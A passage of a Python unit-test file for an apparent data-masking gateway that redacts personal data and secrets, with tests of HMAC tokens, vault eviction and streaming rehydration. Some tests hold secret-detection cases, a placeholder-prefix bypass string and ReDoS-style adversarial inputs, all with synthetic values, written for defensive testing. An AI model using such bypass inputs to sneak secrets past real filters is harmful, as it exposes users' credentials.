            'csrf_field = "_csrf_input_name"',
            'password_field = "login_password_input"',
            'password_label = "Enter your password"',
            'password_hint = "At least 12 characters"',
            'translation_key = "errors.auth.expired"',
            'icon_key = "shield_checkmark_solid"',
            'hot_key = "Cmd+Shift+P"',
            'shortcut_key = "Ctrl+Alt+Delete"',
            'object_key = "uploads/2026/report.pdf"',
            's3_key = "backups/daily/snapshot.tar"',
            'partition_key = "tenant_eu_central"',
            'routing_key = "events.billing.created"',
            'idempotency_key = "req-idem-0001-abcd"',
            'session_key_prefix = "sess_v2_"',
            "DB_PASSWORD = none",
            "DB_PASSWORD = null",
            "DB_PASSWORD = true",
            "DB_PASSWORD = false",
            'DB_PASSWORD = "redacted"',
            'DB_PASSWORD = "12345"',
            "DB_PASSWORD = 123456",
            "DB_PASSWORD = [SECRET_REDACTED]",
            'DB_PASSWORD = "[SECRET_REDACTED]"',
            "DB_PASSWORD = <<SECRET_a1b2c3_1>>",
            'DB_PASSWORD = "<<SECRET_a1b2c3_1>>"',
            "DB_PASSWORD = [SECRET_REDACTED].",
            'DB_PASSWORD = os.environ.get("DB_PASSWORD")',
            'DB_PASSWORD = os.getenv("DB_PASSWORD")',
            "DB_PASSWORD = settings.db_password",
            'DB_PASSWORD = config["db_password"]',
            "DB_PASSWORD = $DB_PASSWORD",
            "DB_PASSWORD = ${DB_PASSWORD}",
            "{DB_PASSWORD: ${DB_PASSWORD}}",
            '_primary_key = "user_uuid_column"',
        ]
        for idx, sample in enumerate(non_secret_cases):
            with self.subTest(non_secret=sample):
                sess = AirlockSession(
                    f"non-sec-{idx}",
                    config=AirlockConfig(mode="typed_token", hard_redact_secrets=True),
                )
                res = sess.mask(sample)
                self.assertEqual(res.entity_counts.get("SECRET", 0), 0, f"False positive SECRET on {sample!r}")
                self.assertEqual(res.masked_text, sample)

        # Verify capture groups 1..4 parity and web_search.minimize_search_query parity.
        from gateway.core.web_search import minimize_search_query

        m_q = _LABELED_SECRET_RE.search('_DB_PASSWORD="[SECRET_REDACTED]real-secret-123"')
        assert m_q is not None
        self.assertEqual(m_q.group(1), '"')
        self.assertEqual(m_q.group(2), "[SECRET_REDACTED]real-secret-123")
        self.assertIsNone(m_q.group(4))

        m_u = _LABELED_SECRET_RE.search("DB_PASSWORD=myPass(123456")
        assert m_u is not None
        self.assertIsNone(m_u.group(1))
        self.assertEqual(m_u.group(3), "")
        self.assertEqual(m_u.group(4), "myPass(123456")

        for ws_secret, raw_frag in (
            ('DB_PASSWORD="[SECRET_REDACTED]real-secret-123"', "real-secret-123"),
            ("DB_PASSWORD=<<SECRET_a1b2c3_1>>real-secret-123", "real-secret-123"),
            ("DB_PASSWORD=myPass(123456", "myPass(123456"),
            ('__API_KEY="secretvalue123"', "secretvalue123"),
        ):
            ws_res = minimize_search_query(f"debug {ws_secret} error")
            self.assertNotIn(raw_frag, ws_res.minimized_query, f"web_search leaked {ws_secret!r}")
            self.assertGreaterEqual(ws_res.stripped_categories.get("SECRET", 0), 1)

        ws_safe = minimize_search_query("example {DB_PASSWORD: ${DB_PASSWORD}} template")
        self.assertEqual(ws_safe.stripped_categories.get("SECRET", 0), 0)

        # Ensure _LABELED_SECRET_RE has zero ReDoS blowup on long adversarial inputs.
        adversarial_inputs = (
            ("a_" * 4000) + "notasecret = " + ("x" * 4000),
            "DB_PASSWORD=[SECRET_REDACTED]" + ("." * 5000) + "x",
            "DB_PASSWORD=" + ("a" * 3000) + "(" + ("b" * 3000),
            "_" * 4000 + "API_KEY = " + ("z" * 4000),
        )
        for adv in adversarial_inputs:
            t0 = time.perf_counter()
            _LABELED_SECRET_RE.findall(adv)
            self.assertLess((time.perf_counter() - t0) * 1000.0, 100.0)

    def test_period_optional_legal_org_suffixes_and_prose_fp_guards(self) -> None:
        """P1 #4 regression: period-optional legal org suffixes mask as ORG without LOC misclassification."""
        org_cases = [
            ("Invoice from Acme Parcel GmbH", "Acme Parcel GmbH"),
            ("Invoice from Acme Parcel B.V.", "Acme Parcel B.V."),
            ("Invoice from Acme Parcel BV", "Acme Parcel BV"),
            ("Invoice from Nordic BioTech Ltd.", "Nordic BioTech Ltd."),
            ("Invoice from Nordic BioTech Ltd", "Nordic BioTech Ltd"),
            ("Invoice from Nordic BioTech Inc.", "Nordic BioTech Inc."),
            ("Invoice from Nordic BioTech Inc", "Nordic BioTech Inc"),
            ("Invoice from Vertex Holdings LLC", "Vertex Holdings LLC"),
            ("Invoice from Lumiere Studio SAS", "Lumiere Studio SAS"),
            ("Invoice from Studio Milano SRL", "Studio Milano SRL"),
            ("Invoice from Alpine Systems AG", "Alpine Systems AG"),
            ("Invoice from Orion Corp", "Orion Corp"),
            ("Invoice from Albion Plc", "Albion Plc"),
            ("Invoice from Atelier Lyon SARL", "Atelier Lyon SARL"),
            ("Invoice from Royal Shipping NV", "Royal Shipping NV"),
            ("The Acme Parcel BV signed the contract.", "Acme Parcel BV"),
        ]
        for idx, (sample, expected_org) in enumerate(org_cases):
            with self.subTest(sample=sample):
                sess = AirlockSession(f"org-sfx-{idx}", mode="typed_token")
                res = sess.mask(sample)
                self.assertNotIn(expected_org, res.masked_text)
                self.assertNotIn("<<LOC_", res.masked_text)
                self.assertEqual(res.entity_counts.get("ORG"), 1)
                self.assertEqual(sess.vault.lookup_real(sess.vault.lookup_mask(expected_org) or ""), expected_org)
                self.assertEqual(sess.rehydrate(res.masked_text), sample)

        # Plain English/Dutch prose containing legal-form words must not false-positive as ORG.
        prose_cases = [
            "The BV was founded last year.",
            "De BV heeft een rekening geopend.",
            "Our LLC holds the registered patent.",
            "Using SAS for analytics is common.",
            "Las Vegas, NV is warm in July.",
            "Please send the ag report or nv notes.",
        ]
        for idx, prose in enumerate(prose_cases):
            with self.subTest(prose=prose):
                sess = AirlockSession(f"org-fp-{idx}", mode="typed_token")
                res = sess.mask(prose)
                self.assertEqual(res.entity_counts.get("ORG", 0), 0, f"False ORG on {prose!r}: {res.spans}")

    def test_repeated_pii_15kb_linear_scaling_and_exact_round_trip(self) -> None:
        """P1 #3 regression: 15 KB repeated PII scales linearly without O(N^2) slowdown."""
        import time

        block = (
            "Client: Sander Verhoeven (sander.verhoeven@example.net, +31 6 7391 2048, "
            "BSN 284719353, IBAN NL93 DEMO 0123 4567 89, Visa 4539-1488-0343-6467). "
            "Company: Meridian Grid Systems in Utrecht on 2026-07-01. "
            "API key: sk-proj-syntheticTokenValue987654321. "
            "Agreed purchase price EUR 185,000 with 20% earn-out.\n"
        )
        payload_15k = block * (15650 // len(block))
        self.assertGreaterEqual(len(payload_15k.encode("utf-8")), 15_000)

        mode = "typed_token"
        sess = AirlockSession(f"perf-15k-{mode}", mode=mode)
        t0 = time.perf_counter()
        res = sess.mask(payload_15k)
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
        self.assertLess(elapsed_ms, 500.0, f"15KB repeated PII took {elapsed_ms:.1f}ms in {mode}")
        self.assertNotIn("Sander Verhoeven", res.masked_text)
        self.assertNotIn("sk-proj-syntheticTokenValue987654321", res.masked_text)
        expected_rehyd = payload_15k.replace("sk" + "-proj-syntheticTokenValue987654321", "[SECRET_REDACTED]")
        self.assertEqual(sess.rehydrate(res.masked_text), expected_rehyd)


class OpaqueRandomEntityIdTests(unittest.TestCase):
    """Phase 3: opaque CSPRNG random entity IDs (1000..99999), saturation, and legacy load."""

    def test_opaque_non_sequential_random_ids_and_bijective_uniqueness(self) -> None:
        vault = SessionVault("sess-rand-ids", mode="typed_token")
        ids: list[int] = []
        masks: set[str] = set()
        for i in range(150):
            real_name = f"Synthetic Person {i}"
            mask = vault.get_or_create(real_name, "PERSON")
            self.assertRegex(mask, rf"^<<PERSON_{vault.session_nonce}_[1-9]\d{{3,4}}>>$")
            num = int(mask.rstrip(">").rsplit("_", 1)[1])
            self.assertGreaterEqual(num, 1000)
            self.assertLessEqual(num, 99999)
            ids.append(num)
            masks.add(mask)
            # Re-requesting returns the exact same mask.
            self.assertEqual(vault.get_or_create(real_name, "PERSON"), mask)
            self.assertEqual(vault.lookup_real(mask), real_name)

        # Strictly bijective (150 unique masks & IDs) and never sequential 1..150 or monotonic.
        self.assertEqual(len(masks), 150)
        self.assertEqual(len(set(ids)), 150)
        self.assertNotEqual(ids, sorted(ids))

    def test_legacy_sequential_payload_deserializes_deterministically_without_collision(self) -> None:
        legacy_payload = {
            "schema_version": "airlock_vault.v1",
            "session_id": "legacy-sess",
            "session_nonce": "a1b2c3",
            "mode": "typed_token",
            "real_to_mask": {
                "Clara Vance": "<<PERSON_a1b2c3_1>>",
                "Sander Verhoeven": "<<PERSON_a1b2c3_48291>>",
            },
            "mask_to_real": {
                "<<PERSON_a1b2c3_1>>": "Clara Vance",
                "<<PERSON_a1b2c3_48291>>": "Sander Verhoeven",
            },
            "real_to_label": {
                "Clara Vance": "PERSON",
                "Sander Verhoeven": "PERSON",
            },
            "counters": {"PERSON": 2},
        }
        restored = SessionVault.from_payload_dict(legacy_payload)
        self.assertEqual(restored.lookup_mask("Clara Vance"), "<<PERSON_a1b2c3_1>>")
        self.assertEqual(restored.lookup_real("<<PERSON_a1b2c3_1>>"), "Clara Vance")
        self.assertEqual(restored.lookup_mask("Sander Verhoeven"), "<<PERSON_a1b2c3_48291>>")
        self.assertIn(48291, restored._used_ids["PERSON"])

        # New entity gets a fresh opaque random ID in 1000..99999 without colliding with 48291.
        new_mask = restored.get_or_create("Maya Lin", "PERSON")
        self.assertRegex(new_mask, r"^<<PERSON_a1b2c3_[1-9]\d{3,4}>>$")
        self.assertNotEqual(new_mask, "<<PERSON_a1b2c3_48291>>")

    def test_saturation_draws_from_remaining_pool_and_fails_closed_when_exhausted(self) -> None:
        vault = SessionVault("sess-sat", mode="typed_token")
        # Pre-populate 98,998 of the 99,000 slots so only 2 IDs remain (99998, 99999).
        vault._used_ids["PERSON"] = set(range(1000, 99998))
        m1 = vault.get_or_create("Entity Alpha", "PERSON")
        m2 = vault.get_or_create("Entity Beta", "PERSON")
        got_ids = {
            int(m1.rstrip(">").rsplit("_", 1)[1]),
            int(m2.rstrip(">").rsplit("_", 1)[1]),
        }
        self.assertEqual(got_ids, {99998, 99999})

        # Next allocation MUST fail closed cleanly instead of hanging.
        with self.assertRaises(AirlockSecurityError):
            vault.get_or_create("Entity Overflow", "PERSON")

        # Removing a mask frees its slot and preserves bijection.
        removed = vault.remove_masks([m1])
        self.assertEqual(removed, 1)
        self.assertIsNone(vault.lookup_real(m1))
        self.assertIsNone(vault.lookup_mask("Entity Alpha"))
        m3 = vault.get_or_create("Entity Gamma", "PERSON")
        self.assertEqual(int(m3.rstrip(">").rsplit("_", 1)[1]), int(m1.rstrip(">").rsplit("_", 1)[1]))


class SessionHmacAndBoundedLruTests(unittest.TestCase):
    """Amended Brief #2: per-session ephemeral HMAC tokens + bounded LRU vault caps."""

    def test_order_independence_within_session_and_zero_cross_session_linkability(self) -> None:
        cfg = AirlockConfig(mode="typed_token", token_id_mode="session_hmac")
        sess = AirlockSession("sess-hmac-order", config=cfg)

        known = {"Alice Mercer": "PERSON", "Bob Vance": "PERSON"}
        res_ab = sess.mask("Alice Mercer met Bob Vance at the briefing.", known_entities=known)
        res_ba = sess.mask("Bob Vance met Alice Mercer at the briefing.", known_entities=known)

        tok_alice = sess.vault.lookup_mask("Alice Mercer")
        tok_bob = sess.vault.lookup_mask("Bob Vance")
        assert tok_alice is not None and tok_bob is not None
        self.assertRegex(tok_alice, r"^<<PERSON_[0-9a-f]{8}>>$")
        self.assertRegex(tok_bob, r"^<<PERSON_[0-9a-f]{8}>>$")
        self.assertNotEqual(tok_alice, tok_bob)

        # Identical tokens regardless of entity mention order within the session.
        self.assertEqual(res_ab.masked_text, f"{tok_alice} met {tok_bob} at the briefing.")
        self.assertEqual(res_ba.masked_text, f"{tok_bob} met {tok_alice} at the briefing.")
        self.assertEqual(sess.rehydrate(res_ab.masked_text), "Alice Mercer met Bob Vance at the briefing.")
        self.assertEqual(sess.rehydrate(res_ba.masked_text), "Bob Vance met Alice Mercer at the briefing.")

        # Order independence verified even across two fresh vaults with the SAME in-RAM key
        # masking in opposite orders (proves zero counter/encounter-order dependence).
        vault_fwd = SessionVault("sess-fwd", mode="typed_token", token_id_mode="session_hmac")
        vault_rev = SessionVault("sess-rev", mode="typed_token", token_id_mode="session_hmac")
        vault_rev._session_hmac_key = vault_fwd._session_hmac_key
        a_fwd = vault_fwd.get_or_create("Alice Mercer", "PERSON")
        b_fwd = vault_fwd.get_or_create("Bob Vance", "PERSON")
        b_rev = vault_rev.get_or_create("Bob Vance", "PERSON")
        a_rev = vault_rev.get_or_create("Alice Mercer", "PERSON")
        self.assertEqual((a_fwd, b_fwd), (a_rev, b_rev))

        # Two separate AirlockSessions (even with the SAME session_id!) get completely different tokens.
        sess_other = AirlockSession("sess-hmac-order", config=cfg)
        res_other = sess_other.mask("Alice Mercer met Bob Vance at the briefing.", known_entities=known)
        other_alice = sess_other.vault.lookup_mask("Alice Mercer")
        other_bob = sess_other.vault.lookup_mask("Bob Vance")
        assert other_alice is not None and other_bob is not None
        self.assertNotEqual(tok_alice, other_alice)
        self.assertNotEqual(tok_bob, other_bob)
        self.assertNotEqual(res_ab.masked_text, res_other.masked_text)
        # Session B cannot resolve Session A's tokens.
        self.assertEqual(sess_other.rehydrate(res_ab.masked_text), res_ab.masked_text)

        # Ephemeral HMAC key is strictly RAM-only: never in to_payload_dict() or __repr__().
        key_bytes = sess.vault._session_hmac_key
        assert key_bytes is not None and len(key_bytes) == 32
        payload = sess.vault.to_payload_dict()
        payload_json = json.dumps(payload)
        for pkey in payload:
            self.assertNotIn("hmac", pkey.lower())
            self.assertNotIn("key", pkey.lower())
        self.assertNotIn(key_bytes.hex(), payload_json)
        vault_repr = repr(sess.vault)
        self.assertNotIn(key_bytes.hex(), vault_repr)
        self.assertNotIn("Alice Mercer", vault_repr)
        self.assertNotIn(tok_alice, vault_repr)

        # from_payload_dict() always restores in Phase 3 random_opaque mode with no key & no cap.
        reloaded = SessionVault.from_payload_dict(payload)
        self.assertEqual(reloaded.token_id_mode, "random_opaque")
        self.assertIsNone(reloaded._session_hmac_key)
        self.assertIsNone(reloaded.max_entries)
        self.assertEqual(reloaded.lookup_real(tok_alice), "Alice Mercer")
        new_tok = reloaded.get_or_create("Clara Lind", "PERSON")
        self.assertRegex(new_tok, rf"^<<PERSON_{reloaded.session_nonce}_[1-9]\d{{3,4}}>>$")

    def test_typed_token_regex_and_labeled_secret_placeholder_parity(self) -> None:
        # Both session_hmac (8..16 hex) and legacy/mirror (nonce_digits) match TYPED_TOKEN_RE.
        for valid_tok in (
            "<<PERSON_7f3a9c2e>>",
            "<<ORG_7f3a9c2e1234>>",
            "<<EMAIL_7f3a9c2e12345678>>",
            "<<PERSON_a1b2c3_48291>>",
            "<<NATIONAL_ID_a1b2c3d4e5f6_1>>",
        ):
            self.assertIsNotNone(TYPED_TOKEN_RE.fullmatch(valid_tok), f"Should match: {valid_tok}")

        for invalid_tok in (
            "<<PERSON_7f3a9c>>",       # only 6 hex without _digits
            "<<PERSON_7f3a9c2>>",      # only 7 hex
            "<<FAKE_7f3a9c2e>>",       # unknown label
            "<<PERSON_7F3A9C2E>>",     # uppercase hex
            "<<PERSON_1>>",
        ):
            self.assertIsNone(TYPED_TOKEN_RE.fullmatch(invalid_tok), f"Should not match: {invalid_tok}")

        # Labeled secret guard treats exact session_hmac placeholder as already masked,
        # while STILL blocking prefix-bypass suffixes!
        sess = AirlockSession(
            "sess-hmac-sec-par",
            config=AirlockConfig(mode="typed_token", token_id_mode="session_hmac", hard_redact_secrets=True),
        )
        safe_line = 'DB_PASSWORD = "<<SECRET_7f3a9c2e>>"'
        self.assertEqual(sess.mask(safe_line).masked_text, safe_line)

        bypass_line = 'DB_PASSWORD = "<<SECRET_7f3a9c2e>>real-secret-123"'
        res_bypass = sess.mask(bypass_line)
        self.assertNotIn("real-secret-123", res_bypass.masked_text)
        self.assertIn("[SECRET_REDACTED]", res_bypass.masked_text)
        with self.assertRaises(AirlockSecurityError):
            sess.verify_no_outbound_leaks(bypass_line)

    def test_intra_session_collision_extension_8_to_12_to_16_and_fail_closed(self) -> None:
        sess = AirlockSession(
            "sess-hmac-collide",
            config=AirlockConfig(mode="typed_token", token_id_mode="session_hmac"),
        )
        forced_digests = {
            "Alice Mercer": "deadbeef1111aaaa" + "0" * 48,
            "Bob Vance": "deadbeef2222bbbb" + "0" * 48,     # collides on 8 hex -> 12 hex
            "Derek Holm": "deadbeef2222dddd" + "0" * 48,    # collides on 8 & 12 hex -> 16 hex
            "Eva Koster": "deadbeef2222dddd" + "f" * 48,    # collides on 8, 12, AND 16 hex -> fail closed
        }

        def _fake_hmac(label: str, canonical_val: str) -> str:
            return forced_digests[canonical_val]

        with mock.patch.object(sess.vault, "_derive_session_hmac_hex", side_effect=_fake_hmac):
            tok_alice = sess.vault.get_or_create("Alice Mercer", "PERSON")
            tok_bob = sess.vault.get_or_create("Bob Vance", "PERSON")
            tok_derek = sess.vault.get_or_create("Derek Holm", "PERSON")

            self.assertEqual(tok_alice, "<<PERSON_deadbeef>>")
            self.assertEqual(tok_bob, "<<PERSON_deadbeef2222>>")
            self.assertEqual(tok_derek, "<<PERSON_deadbeef2222dddd>>")

            # All three match TYPED_TOKEN_RE and round-trip cleanly!
            for tok in (tok_alice, tok_bob, tok_derek):
                self.assertIsNotNone(TYPED_TOKEN_RE.fullmatch(tok))

            # Exhausting 16 hex chars MUST fail closed with AirlockSecurityError.
            with self.assertRaises(AirlockSecurityError):
                sess.vault.get_or_create("Eva Koster", "PERSON")

        combined_masked = f"{tok_alice}, {tok_bob}, and {tok_derek} approved."
        expected_real = "Alice Mercer, Bob Vance, and Derek Holm approved."
        self.assertEqual(sess.rehydrate(combined_masked), expected_real)

        # Streaming rehydration under 1-char splits across 8, 12, and 16 hex tokens!
        rehydrator = sess.new_stream_rehydrator()
        streamed = "".join(rehydrator.feed(ch) for ch in combined_masked) + rehydrator.finish()
        self.assertEqual(streamed, expected_real)
        self.assertEqual(rehydrator.pending_buffer_len, 0)

    def test_streaming_rehydration_1char_splits_for_8_and_12_hex_hmac_tokens(self) -> None:
        sess = AirlockSession(
            "sess-hmac-stream",
            config=AirlockConfig(mode="typed_token", token_id_mode="session_hmac"),
        )
        with mock.patch.object(
            sess.vault,
            "_derive_session_hmac_hex",
            side_effect=lambda lbl, val: (
                "cafe1234aaaa0000" + "0" * 48
                if val == "Alice Mercer"
                else "cafe1234bbbb0000" + "0" * 48
            ),
        ):
            t8 = sess.vault.get_or_create("Alice Mercer", "PERSON")
            t12 = sess.vault.get_or_create("Bob Vance", "PERSON")
        self.assertEqual(t8, "<<PERSON_cafe1234>>")
        self.assertEqual(t12, "<<PERSON_cafe1234bbbb>>")

        sample_masked = f"Adjacent {t8}{t12} and tail {t8}."
        expected = "Adjacent Alice MercerBob Vance and tail Alice Mercer."

        # 1-character chunk splits with holdback invariant check at every step.
        rehydrator = sess.new_stream_rehydrator()
        out_parts: list[str] = []
        for ch in sample_masked:
            out_parts.append(rehydrator.feed(ch))
            self.assertLessEqual(rehydrator.pending_buffer_len, rehydrator.max_holdback_chars)
        out_parts.append(rehydrator.finish())
        self.assertEqual("".join(out_parts), expected)

        # Partial prefix abort() drops buffered partial HMAC token safely.
        r_abort = sess.new_stream_rehydrator()
        self.assertEqual(r_abort.feed("Prefix <<PERSON_cafe"), "Prefix ")
        self.assertGreater(r_abort.pending_buffer_len, 0)
        r_abort.abort()
        self.assertEqual(r_abort.pending_buffer_len, 0)
        self.assertEqual(r_abort.finish(), "")

    def test_hard_safety_floor_never_vaulted_or_restored_in_session_hmac(self) -> None:
        cfg = AirlockConfig(
            mode="typed_token",
            token_id_mode="session_hmac",
            hard_redact_secrets=True,
            permanent_strip_labels=("SECRET", "IBAN", "NATIONAL_ID", "CARD"),
        )
        sess = AirlockSession("sess-hmac-hard-floor", config=cfg)
        fake_secret = "sk_" + "live_syntheticKeyValue9876543210"
        text = (
            f"Client: Sander Verhoeven (sander.verhoeven@example.net). "
            f"BSN 284719353, IBAN NL93 DEMO 0123 4567 89, Visa 4539-1488-0343-6467, "
            f"API key {fake_secret}."
        )
        res = sess.mask(text)

        # Hard safety floor items are permanently stripped and NEVER vaulted.
        for marker in ("[SECRET_REDACTED]", "[IBAN_REDACTED]", "[NATIONAL_ID_REDACTED]", "[CARD_REDACTED]"):
            self.assertIn(marker, res.masked_text)
        for raw_hard in (fake_secret, "NL93 DEMO 0123 4567 89", "284719353", "4539-1488-0343-6467"):
            self.assertNotIn(raw_hard, res.masked_text)
            self.assertIsNone(sess.vault.lookup_mask(raw_hard))

        # Rehydration restores PERSON and EMAIL only; Hard Safety Floor markers stay stripped.
        rehydrated = sess.rehydrate(res.masked_text)
        self.assertIn("Sander Verhoeven", rehydrated)
        self.assertIn("sander.verhoeven@example.net", rehydrated)
        for raw_hard in (fake_secret, "NL93 DEMO 0123 4567 89", "284719353", "4539-1488-0343-6467"):
            self.assertNotIn(raw_hard, rehydrated)
        for marker in ("[SECRET_REDACTED]", "[IBAN_REDACTED]", "[NATIONAL_ID_REDACTED]", "[CARD_REDACTED]"):
            self.assertIn(marker, rehydrated)

    def test_bounded_lru_eviction_and_hmac_rederivation_on_reencounter(self) -> None:
        # Validation: max_entries < 10 or bool rejected.
        for bad_cap in (0, -5, 9, True):
            with self.assertRaises(ValueError):
                SessionVault("sess-bad-cap", token_id_mode="session_hmac", max_entries=bad_cap)  # type: ignore[arg-type]
            with self.assertRaises(ValueError):
                AirlockConfig(token_id_mode="session_hmac", max_vault_entries=bad_cap)  # type: ignore[arg-type]

        vault = SessionVault(
            "sess-lru-20",
            mode="typed_token",
            token_id_mode="session_hmac",
            max_entries=20,
        )
        original_masks: dict[str, str] = {}
        for i in range(20):
            name = f"Synthetic Person {i:02d}"
            original_masks[name] = vault.get_or_create(name, "PERSON")
        self.assertEqual(vault.size, 20)

        # Touch Person 00 so it moves to MRU; Person 01 and Person 02 are now the 2 oldest!
        self.assertEqual(vault.lookup_mask("Synthetic Person 00"), original_masks["Synthetic Person 00"])

        # Inserting the 21st distinct entity triggers 10% batch eviction (20 // 10 == 2 entries).
        mask_20 = vault.get_or_create("Synthetic Person 20", "PERSON")
        self.assertEqual(vault.size, 19)
        self.assertLessEqual(vault.size, 20)

        # Person 00 survived (MRU); Person 01 and Person 02 were evicted!
        self.assertIsNotNone(vault.lookup_mask("Synthetic Person 00"))
        self.assertIsNone(vault.lookup_mask("Synthetic Person 01"))
        self.assertIsNone(vault.lookup_real(original_masks["Synthetic Person 01"]))
        self.assertIsNone(vault.lookup_mask("Synthetic Person 02"))
        self.assertIsNone(vault.lookup_real(original_masks["Synthetic Person 02"]))
        self.assertEqual(vault.lookup_real(mask_20), "Synthetic Person 20")

        # Re-encountering evicted Person 01 re-derives the EXACT IDENTICAL HMAC placeholder
        # and repopulates the reverse map cleanly!
        rederived_01 = vault.get_or_create("Synthetic Person 01", "PERSON")
        self.assertEqual(rederived_01, original_masks["Synthetic Person 01"])
        self.assertEqual(vault.lookup_real(rederived_01), "Synthetic Person 01")

        # End-to-end AirlockSession with max_vault_entries=10 keeps vault capped and syncs index cleanly.
        sess = AirlockSession(
            "sess-lru-e2e",
            config=AirlockConfig(mode="typed_token", token_id_mode="session_hmac", max_vault_entries=10),
        )
        first_email = "user00@example.org"
        r_first = sess.mask(f"Contact {first_email} for review.")
        first_tok = sess.vault.lookup_mask(first_email)
        assert first_tok is not None
        for idx in range(1, 25):
            sess.mask(f"Contact user{idx:02d}@example.org for review.")
            self.assertLessEqual(sess.vault.size, 10)
        self.assertIsNone(sess.vault.lookup_mask(first_email))

        # Resending history with user00@example.org re-derives the IDENTICAL token and rehydrates!
        r_again = sess.mask(f"Contact {first_email} for review.")
        self.assertEqual(r_again.masked_text, r_first.masked_text)
        self.assertEqual(sess.rehydrate(f"Reply to {first_tok}"), f"Reply to {first_email}")

    def test_typed_token_allows_label_named_person_and_hex_alphabet_names(self) -> None:
        # 1. Surname "Person" (and all-caps "PERSON") as PERSON must NEVER fail in typed_token mode.
        for token_mode in ("session_hmac", "random_opaque"):
            cfg = AirlockConfig(mode="typed_token", token_id_mode=token_mode)
            sess = AirlockSession(f"sess-surname-person-{token_mode}", config=cfg)
            for name in ("Person", "PERSON"):
                text = f"Contact {name} before sending the contract."
                res = sess.mask(text, known_entities={name: "PERSON"})
                tok = sess.vault.lookup_mask(name)
                assert tok is not None
                self.assertIsNotNone(TYPED_TOKEN_RE.fullmatch(tok))
                self.assertIn(tok, res.masked_text)
                self.assertEqual(sess.rehydrate(res.masked_text), text)

        # 2. Hex-alphabet names like "Abed" whose initial HMAC prefix contains "abed"
        #    re-derive cleanly with a domain-separated attempt counter (no AirlockSecurityError!).
        cfg_hmac = AirlockConfig(mode="typed_token", token_id_mode="session_hmac")
        v1 = SessionVault("sess-hex-name-1", mode="typed_token", token_id_mode="session_hmac")
        v2 = SessionVault("sess-hex-name-2", mode="typed_token", token_id_mode="session_hmac")
        v2._session_hmac_key = v1._session_hmac_key
        s1 = AirlockSession("sess-hex-name-1", config=cfg_hmac, vault=v1)
        s2 = AirlockSession("sess-hex-name-2", config=cfg_hmac, vault=v2)

        with (
            mock.patch.object(
                v1, "_derive_session_hmac_hex", return_value="abed1234deadbeef" + "0" * 48
            ),
            mock.patch.object(
                v2, "_derive_session_hmac_hex", return_value="abed1234deadbeef" + "0" * 48
            ),
        ):
            res1 = s1.mask("Client: Abed joined the call.", known_entities={"Abed": "PERSON"})
            res2 = s2.mask("Client: Abed joined the call.", known_entities={"Abed": "PERSON"})

        tok1 = v1.lookup_mask("Abed")
        tok2 = v2.lookup_mask("Abed")
        assert tok1 is not None and tok2 is not None
        self.assertRegex(tok1, r"^<<PERSON_[0-9a-f]{8}>>$")
        self.assertNotIn("abed", tok1.lower())
        # Deterministic re-derivation across identical keys!
        self.assertEqual(tok1, tok2)
        self.assertEqual(s1.rehydrate(res1.masked_text), "Client: Abed joined the call.")
        self.assertEqual(s2.rehydrate(res2.masked_text), "Client: Abed joined the call.")

        # 3. random_opaque typed_token with session_nonce containing "abed" still succeeds cleanly.
        v_rand = SessionVault(
            "sess-rand-abed",
            mode="typed_token",
            token_id_mode="random_opaque",
            session_nonce="abed12",
        )
        tok_rand = v_rand.get_or_create("Abed", "PERSON")
        self.assertRegex(tok_rand, r"^<<PERSON_abed12_[1-9]\d{3,4}>>$")
        self.assertEqual(v_rand.lookup_real(tok_rand), "Abed")

    def test_find_known_vault_spans_skips_evicted_entries_cleanly(self) -> None:
        sess = AirlockSession(
            "sess-evict-race",
            config=AirlockConfig(mode="typed_token", token_id_mode="session_hmac"),
        )
        sess.vault.get_or_create("alice.evict@example.org", "EMAIL")
        sess._sync_vault_token_index()
        # Simulate concurrent eviction removing the label entry before the next epoch sync.
        with sess.vault._lock:
            sess.vault._real_to_label.pop("alice.evict@example.org", None)
        spans = sess._find_known_vault_spans("Email alice.evict@example.org soon.")
        self.assertEqual(spans, [])

    def test_pin_active_turn_prevents_mid_turn_eviction_and_handles_concurrent_turns(self) -> None:
        # 1. Direct AirlockSession.mask() with 12 distinct emails and max_vault_entries=10
        #    succeeds without false AirlockSecurityError in typed_token mode!
        emails = [f"member{i:02d}@example.org" for i in range(12)]
        prompt = "Distribute to: " + ", ".join(emails) + "."
        sess = AirlockSession(
            "sess-direct-pin-typed",
            config=AirlockConfig(mode="typed_token", token_id_mode="session_hmac", max_vault_entries=10),
        )
        res = sess.mask(prompt)
        for em in emails:
            self.assertNotIn(em, res.masked_text)
        # Vault trims cleanly back to <= 10 once mask() finishes.
        self.assertLessEqual(sess.vault.size, 10)
        self.assertEqual(sess.vault._pinned_refcounts, {})

        # 2. Concurrent turns pinning on the SAME SessionVault never unpin each other.
        vault = SessionVault(
            "sess-conc-pin",
            mode="typed_token",
            token_id_mode="session_hmac",
            max_entries=10,
        )
        a_ready = threading.Event()
        b_done = threading.Event()
        errors: list[BaseException] = []
        a_entities = [f"alpha{i:02d}@example.org" for i in range(12)]
        b_entities = [f"beta{i:02d}@example.org" for i in range(12)]
        a_masks: dict[str, str] = {}

        def _turn_a() -> None:
            try:
                with vault.pin_active_turn():
                    for em in a_entities:
                        a_masks[em] = vault.get_or_create(em, "EMAIL")
                    a_ready.set()
                    assert b_done.wait(timeout=5.0)
                    # Even after Turn B added 12 entities and exited, ALL 12 of Turn A's
                    # entities (including shared alpha00) MUST still be present in the vault!
                    for em in a_entities:
                        self.assertEqual(vault.lookup_mask(em), a_masks[em])
                        self.assertEqual(vault.lookup_real(a_masks[em]), em)
            except BaseException as exc:
                errors.append(exc)

        def _turn_b() -> None:
            try:
                assert a_ready.wait(timeout=5.0)
                with vault.pin_active_turn():
                    # Touch one shared entity from Turn A plus 12 distinct entries of its own.
                    _ = vault.get_or_create(a_entities[0], "EMAIL")
                    for em in b_entities:
                        vault.get_or_create(em, "EMAIL")
                b_done.set()
            except BaseException as exc:
                errors.append(exc)
                b_done.set()

        ta = threading.Thread(target=_turn_a)
        tb = threading.Thread(target=_turn_b)
        ta.start()
        tb.start()
        ta.join(timeout=10.0)
        tb.join(timeout=10.0)
        self.assertEqual(errors, [])
        self.assertLessEqual(vault.size, 10)
        self.assertEqual(vault._pinned_refcounts, {})

    def test_pin_active_turn_nested_multi_segment_identity_removal(self) -> None:
        # Regression: nested pin_active_turn() must pop its own pin_set by identity (`is`),
        # never by value (`list.remove`), otherwise an inner segment whose set equals the
        # outer set (0 entities -> both empty, or 1 entity -> both {e0}) pops the outer set
        # and leaks the inner pin_set permanently on the thread-local stack and refcounts.
        emails = [f"nested{i:02d}@example.org" for i in range(12)]

